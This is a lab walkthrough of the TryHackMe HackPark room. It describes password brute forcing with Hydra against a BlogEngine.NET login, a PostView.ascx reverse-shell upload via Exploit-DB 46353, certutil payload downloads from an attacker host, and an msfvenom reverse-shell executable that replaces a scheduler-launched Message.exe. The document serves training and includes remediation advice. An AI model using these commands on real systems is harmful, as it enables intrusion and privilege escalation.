# HackPark — TryHackMe Walkthrough

A walkthrough of the **HackPark** room on TryHackMe, covering Windows network reconnaissance, BlogEngine.NET discovery, password brute-force testing against the administrative login, exploitation of a vulnerable **BlogEngine.NET 3.3.6.0** installation, and Windows privilege escalation through an insecurely managed scheduled-task/service application.

The target exposes an IIS web server and Remote Desktop. Directory enumeration reveals the BlogEngine.NET application and its administrative login. After identifying the login request with Burp Suite, the report uses Hydra with a password wordlist to discover weak administrative credentials. Once authenticated, the BlogEngine.NET version is identified as `3.3.6.0`; the report adapts the Exploit-DB 46353 proof of concept and uploads a modified `PostView.ascx` file containing a reverse-shell callback. The resulting shell runs as the IIS application-pool identity, `iis apppool\blog`.

For privilege escalation, the report runs WinPEAS and examines the `SystemScheduler` installation. Although the initially considered `WService.exe` replacement is not possible, event logs show that `Message.exe` is launched by the scheduler. The report renames the original executable and places a generated Windows payload in its place. When the scheduled task executes the replacement, the callback provides a higher-privileged shell, allowing retrieval of the user and root flags.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable TryHackMe lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses, credentials, callback addresses, and flags are lab-specific. Credentials and flag values from the original report are intentionally not reproduced in this public write-up.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | HackPark |
| Difficulty | Easy |
| Operating System | Windows Server 2012 R2 (Windows version 6.3.9600 observed in the shell) |
| Machine Type | Windows Boot2Root |
| Primary Services | HTTP (80), RDP (3389) |
| Web Server | Microsoft IIS 8.5 |
| Web Application | BlogEngine.NET 3.3.6.0 |
| Initial Vulnerability | BlogEngine.NET file-upload / post-view exploitation |
| Exploit Reference | Exploit-DB 46353 |
| Initial Access | Uploaded ASP.NET reverse-shell payload |
| Initial User Context | `IIS APPPOOL\blog` |
| Privilege Escalation | Scheduled-task application executable replacement |
| Relevant Component | `SystemScheduler` / `Message.exe` |
| Final Access | High-privileged Windows shell (Administrator context in report) |

## Scope

The assessment covers the exposed HTTP and RDP services, web directory enumeration, BlogEngine.NET administrative authentication, password-guessing risk, version identification, exploitation through a modified `PostView.ascx` file, reverse-shell access under the IIS application pool, Windows local enumeration with WinPEAS, analysis of the SystemScheduler application and its event logs, executable replacement, and retrieval of the user and root flags.

## Objectives

- Enumerate exposed ports and identify service versions.
- Enumerate the web root and locate the BlogEngine.NET administrative login.
- Capture the full login request using Burp Suite.
- Assess weak administrative authentication using Hydra and a password wordlist.
- Authenticate to the BlogEngine.NET administration panel.
- Identify BlogEngine.NET version `3.3.6.0`.
- Review and adapt Exploit-DB 46353 for the lab target.
- Upload a modified `PostView.ascx` reverse-shell file.
- Establish a callback and verify the initial IIS application-pool identity.
- Transfer and run WinPEAS for local enumeration.
- Identify the SystemScheduler installation and inspect its event logs.
- Determine which executable is launched by the scheduled task.
- Replace the task-launched `Message.exe` with a lab payload.
- Receive the higher-privileged shell and retrieve both flags.

## Skills & Tools

`Nmap` · `Gobuster` · `IIS` · `BlogEngine.NET` · `Burp Suite` · `Hydra` · `RockYou` · `Exploit-DB 46353` · `ASP.NET` · `PostView.ascx` · `Netcat` · `Reverse Shell` · `WinPEAS` · `Windows Enumeration` · `SystemScheduler` · `Windows Scheduled Tasks` · `msfvenom` · `Certutil`

## Attack Path

```text
Nmap reconnaissance
        |
        v
IIS web service discovered
        |
        v
Gobuster directory enumeration
        |
        v
BlogEngine.NET administrative login found
        |
        v
Capture login request with Burp Suite
        |
        v
Hydra password-guessing assessment
        |
        v
Authenticate to BlogEngine.NET
        |
        v
Identify BlogEngine.NET 3.3.6.0
        |
        v
Adapt Exploit-DB 46353
        |
        v
Upload modified PostView.ascx
        |
        v
Trigger reverse shell
        |
        v
Initial shell: IIS APPPOOL\blog
        |
        v
Transfer and execute WinPEAS
        |
        v
Enumerate SystemScheduler and event logs
        |
        v
Identify scheduled execution of Message.exe
        |
        v
Replace task-launched executable with payload
        |
        v
Receive higher-privileged Windows shell
        |
        v
Retrieve user.txt and root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a service and version scan:

```bash
nmap -sC -sV -p- <TARGET_IP>
```

The report identifies an IIS web server on port `80` and Remote Desktop on port `3389`. The HTTP service reports Microsoft IIS 8.5 and exposes the HackPark website.

| Port | Service | Observation |
|---|---|---|
| 80 | HTTP | Microsoft IIS 8.5 |
| 3389 | RDP | Microsoft Remote Desktop |
| Additional high ports | MSRPC | Windows RPC endpoints |

The Nmap output also provides Windows host information, which is useful when selecting Windows-specific enumeration and exploitation techniques.

![HackPark walkthrough evidence 01](assets/hackpark-stage-01.png)

### 2. Web Directory Enumeration

Enumerate the web server to identify hidden directories and administrative functionality:

```bash
gobuster dir -u http://<TARGET_IP>/ \
  -w <WORDLIST_PATH>
```

The report discovers the BlogEngine.NET application and its administrative login page. The login endpoint is:

```text
/Account/login.aspx?ReturnURL=/admin
```

The presence of an administrative login provides a path for testing authentication security.

![HackPark walkthrough evidence 02](assets/hackpark-stage-02.png)

### 3. Capture the Login Request with Burp Suite

The report assumes the administrative username may be `admin` and uses Burp Suite to capture the complete login request. This is important because the application uses an ASP.NET form and includes fields such as `__VIEWSTATE` in the request body.

The login URL is:

```text
http://<TARGET_IP>/Account/login.aspx?ReturnURL=/admin
```

Capture a legitimate failed login request and identify the request method, path, form fields, and response text. The report uses the application's `Login failed` response as the failure indicator for Hydra.

The screenshots show the login endpoint and the raw POST request captured in Burp Suite.

![HackPark walkthrough evidence 03](assets/hackpark-stage-03.png)

![HackPark walkthrough evidence 04](assets/hackpark-stage-04.png)

### 4. Password-Guessing Assessment with Hydra

The report uses Hydra with `rockyou.txt` to test the suspected `admin` account. The important part is reproducing the captured request correctly, including the ASP.NET form parameters and the failure string.

A generic request pattern is shown below; the exact request body and parameter names must be taken from the current Burp capture because ASP.NET view-state values can be session-specific:

```bash
hydra -l admin -P <WORDLIST_PATH> <TARGET_IP> \
  http-post-form \
  "/Account/login.aspx?ReturnURL=/admin:<FORM_PARAMETERS>:F=Login failed"
```

The original report identifies a weak administrative password. Its value is omitted here because this is a public repository and the credential is lab-specific.

Use this stage only against the authorized TryHackMe target. In a real assessment, obtain explicit authorization and use a controlled, rate-limited password audit.

![HackPark walkthrough evidence 05](assets/hackpark-stage-05.png)

The next screenshot records the completed Hydra run and the credential-discovery result.

![HackPark walkthrough evidence 06](assets/hackpark-stage-06.png)

### 5. Initial Access — BlogEngine.NET Administration

After authenticating, the report accesses the BlogEngine.NET administration dashboard. Further enumeration identifies the installed application version as **3.3.6.0**.

The report references the following proof of concept:

[Exploit-DB 46353 — BlogEngine.NET](https://www.exploit-db.com/exploits/46353)

The administration interface exposes functionality that can be abused by the version-specific proof of concept. The next step adapts the payload to the target and prepares a reverse-shell callback.

![HackPark walkthrough evidence 07](assets/hackpark-stage-07.png)

### 6. Prepare the `PostView.ascx` Reverse-Shell Payload

The report modifies the exploit file and prepares an ASP.NET user-control payload named:

```text
PostView.ascx
```

The payload is configured with the attacking machine's reachable lab VPN address and the callback port. The report's screenshot shows the C# reverse-shell logic and the callback configuration.

Use the correct address and port for your own TryHackMe VPN session. Do not use a public or unrelated host as the callback destination.

![HackPark walkthrough evidence 08](assets/hackpark-stage-08.png)

### 7. Start a Netcat Listener and Trigger the Payload

Start a listener on the port configured in the ASP.NET payload:

```bash
nc -nvlp 9001
```

The report then triggers the uploaded user control by requesting the application with the relevant theme path:

```text
http://<TARGET_IP>/?theme=../../App_Data/files
```

The original report uses this path to cause the uploaded file to be loaded by BlogEngine.NET. The browser request and listener are shown in the screenshots below.

![HackPark walkthrough evidence 09](assets/hackpark-stage-09.png)

![HackPark walkthrough evidence 10](assets/hackpark-stage-10.png)

![HackPark walkthrough evidence 11](assets/hackpark-stage-11.png)

### 8. Confirm the Initial Shell

When the payload executes, the listener receives a Windows command shell. Verify the identity:

```cmd
whoami
```

The report confirms the initial context:

```text
iis apppool\blog
```

This is a low-privileged IIS application-pool identity. Local enumeration is required to identify a path to a more privileged account.

![HackPark walkthrough evidence 12](assets/hackpark-stage-12.png)

## Windows Privilege Escalation

### 9. Transfer and Run WinPEAS

The report transfers `winPEAS.exe` to a writable and executable temporary directory and runs it for local enumeration.

A typical transfer workflow is to host the file from the attacking machine:

```bash
python3 -m http.server 80
```

Then retrieve it from the Windows target:

```cmd
certutil.exe -urlcache -split -f http://<ATTACKER_IP>/winPEAS.exe C:\Windows\Temp\winPEAS.exe
```

Run the enumeration tool:

```cmd
C:\Windows\Temp\winPEAS.exe
```

The report's output highlights potentially interesting services and scheduled-task-related configuration.

![HackPark walkthrough evidence 13](assets/hackpark-stage-13.png)

### 10. Inspect the SystemScheduler Findings

WinPEAS identifies services and application components associated with SystemScheduler. The report first considers replacing `WService.exe`, but finds that this file cannot be replaced in the current context.

Instead of stopping at that finding, the report inspects the application's `Events` directory and its log file to understand which programs are executed by the scheduler.

![HackPark walkthrough evidence 14](assets/hackpark-stage-14.png)

### 11. Identify `Message.exe` in the Scheduler Event Logs

The report navigates to the SystemScheduler event directory:

```cmd
cd "C:\Program Files (x86)\SystemScheduler\Events"
dir
type <SCHEDULER_LOG_FILE>
```

The event log records process execution and shows `Message.exe` being launched by the scheduler. This identifies a different executable to investigate.

The key observation is that the scheduler launches `Message.exe` as part of its recurring activity. The report uses this execution behavior as the basis for the privilege-escalation path.

![HackPark walkthrough evidence 15](assets/hackpark-stage-15.png)

### 12. Generate a Windows Reverse-Shell Payload

The report generates an encoded Windows payload using `msfvenom`. Its example uses a reverse TCP shell and an x86 executable:

```bash
msfvenom -p windows/shell_reverse_tcp \
  LHOST=<ATTACKER_IP> LPORT=<CALLBACK_PORT> \
  -e x86/shikata_ga_nai -i 1 \
  -f exe -a x86 --platform windows \
  -o Message.exe
```

The callback address and port must match the listener. The generated file is named `Message.exe` to match the executable identified in the scheduler event logs.

![HackPark walkthrough evidence 16](assets/hackpark-stage-16.png)

### 13. Prepare the Executable Replacement

The report renames the existing `Message.exe` in the SystemScheduler directory to a backup-style name, then prepares the replacement payload under the expected executable name.

The screenshot shows the rename operation and the resulting directory listing. This is the key transition from identifying the scheduled executable to controlling what is launched.

Only perform executable replacement in the isolated lab. In production, this behavior indicates a serious permissions or application-integrity failure.

![HackPark walkthrough evidence 17](assets/hackpark-stage-17.png)

### 14. Start the Listener and Transfer the Replacement Payload

Start a Netcat listener on the port configured in the generated executable:

```bash
nc -nvlp <CALLBACK_PORT>
```

The report's example uses port `1234`.

Host the replacement executable on the attacking machine:

```bash
python3 -m http.server 80
```

Download it to the target using Certutil:

```cmd
certutil.exe -urlcache -split -f http://<ATTACKER_IP>:80/Message.exe Message.exe
```

The screenshots show the listener and successful file transfer.

![HackPark walkthrough evidence 18](assets/hackpark-stage-18.png)

![HackPark walkthrough evidence 19](assets/hackpark-stage-19.png)

### 15. Wait for Scheduled Execution and Verify the Higher-Privileged Shell

The report waits for SystemScheduler to execute the replaced `Message.exe`. When the scheduled process runs, the listener receives a new connection.

Verify the identity:

```cmd
whoami
```

The resulting shell provides the privileges needed to access the Administrator and user flag locations. The report then navigates to the relevant user Desktop and Administrator Desktop directories.

![HackPark walkthrough evidence 20](assets/hackpark-stage-20.png)

![HackPark walkthrough evidence 21](assets/hackpark-stage-21.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| BlogEngine.NET administrative interface exposed | Medium | Exposes sensitive content-management functionality |
| Weak administrative password | High | Allows unauthorized access to the blog administration panel |
| Vulnerable BlogEngine.NET 3.3.6.0 installation | Critical | Enables an attacker to upload and execute a server-side payload |
| Reverse shell runs as `IIS APPPOOL\blog` | High | Provides an initial foothold on the Windows host |
| SystemScheduler execution behavior and weak file permissions | Critical | Allows control over a program executed by a privileged scheduled process |
| Replacement of scheduled `Message.exe` | Critical | Provides a path to higher-privileged command execution |
| Higher-privileged shell and flag access | Critical | Demonstrates compromise of the Windows host |

## Remediation Recommendations

- Upgrade BlogEngine.NET to a supported, patched version.
- Remove or restrict administrative interfaces from untrusted networks.
- Enforce strong, unique administrative passwords and multi-factor authentication where supported.
- Implement rate limiting, account lockout, and monitoring for repeated failed login attempts.
- Protect authentication endpoints against automated password guessing.
- Review file-upload functionality and restrict upload types, paths, and content.
- Prevent uploaded ASP.NET files from being executed as server-side code.
- Run IIS application pools with the minimum required privileges.
- Review Windows service and scheduled-task permissions.
- Ensure executable files and their parent directories are writable only by trusted administrators.
- Protect scheduler configuration, event directories, and task-launched binaries against modification by low-privileged accounts.
- Monitor changes to scheduled-task executables and unexpected child processes.
- Remove unnecessary scheduled tasks and legacy applications.
- Rotate exposed credentials and investigate possible persistence after compromise.
- Apply Windows security updates and maintain endpoint detection and response monitoring.

## References

- [TryHackMe — HackPark](https://tryhackme.com/room/hackpark)
- [Exploit-DB 46353 — BlogEngine.NET](https://www.exploit-db.com/exploits/46353)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster](https://github.com/OJ/gobuster)
- [Hydra](https://github.com/vanhauser-thc/thc-hydra)
- [Burp Suite Documentation](https://portswigger.net/burp/documentation)
- [WinPEAS — PEASS-ng](https://github.com/peass-ng/PEASS-ng)
- [Metasploit Framework](https://github.com/rapid7/metasploit-framework)
- [Microsoft — Windows Scheduled Tasks](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-scheduler-start-page)

---

*All 21 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and follow the original DOCX order: Nmap scan, Gobuster directory enumeration, login URL, Burp Suite POST request, failed-login response, Hydra result, BlogEngine administration dashboard, `PostView.ascx` reverse-shell payload, Netcat listener, theme-path trigger request, browser view after trigger, initial IIS application-pool shell, WinPEAS output, service findings, SystemScheduler event logs, msfvenom payload generation, executable rename and directory listing, listener, payload transfer, user flag evidence, and final Administrator/root flag evidence. Commands use placeholders for target and callback addresses; passwords and flags are omitted.*
